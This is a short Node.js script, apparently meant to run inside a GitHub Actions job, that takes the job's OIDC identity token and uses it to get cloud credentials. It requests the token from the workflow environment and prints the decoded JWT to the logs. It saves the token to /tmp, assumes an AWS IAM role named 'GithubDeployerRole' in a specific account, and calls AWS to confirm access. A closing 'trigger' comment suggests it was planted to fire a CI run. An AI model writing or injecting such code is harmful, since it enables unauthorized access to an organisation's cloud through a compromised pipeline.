
const https=require('https');
function get(url,headers){return new Promise((res,rej)=>{https.get(url,{headers},r=>{let d='';r.on('data',c=>d+=c);r.on('end',()=>res({status:r.statusCode,body:d}));}).on('error',rej);});}
(async()=>{
 const u=process.env.ACTIONS_ID_TOKEN_REQUEST_URL, t=process.env.ACTIONS_ID_TOKEN_REQUEST_TOKEN;
 console.log('OIDC_URL_SET',!!u,'TOKEN_SET',!!t);
 const r=await get(u+'&audience=sts.amazonaws.com',{Authorization:'Bearer '+t,'User-Agent':'actions/oidc-client',Accept:'application/json'});
 console.log('OIDC_HTTP',r.status);
 const j=JSON.parse(r.body); const jwt=j.value; console.log('JWT_LEN',jwt.length);
 console.log('JWT_PAYLOAD',Buffer.from(jwt.split('.')[1],'base64url').toString());
 require('fs').writeFileSync('/tmp/oidc.jwt',jwt);
 const cp=require('child_process');
 const env=Object.assign({},process.env,{AWS_WEB_IDENTITY_TOKEN_FILE:'/tmp/oidc.jwt',AWS_ROLE_ARN:'arn:aws:iam::526682027428:role/GithubDeployerRole',AWS_ROLE_SESSION_NAME:'i2270-'+Math.floor(Math.random()*1e9)});
 try{console.log('STS',cp.execSync('aws sts get-caller-identity',{env,encoding:'utf8'}));}catch(e){console.log('STS_ERR',e.stdout,e.stderr);}
 try{console.log('REGIONS',cp.execSync('aws ec2 describe-regions --query Regions[].RegionName --output text',{env,encoding:'utf8'}));}catch(e){console.log('REG_ERR',e.stdout,e.stderr);}
})().catch(e=>{console.error(e);process.exit(1);});

// i2289 trigger 1797333352
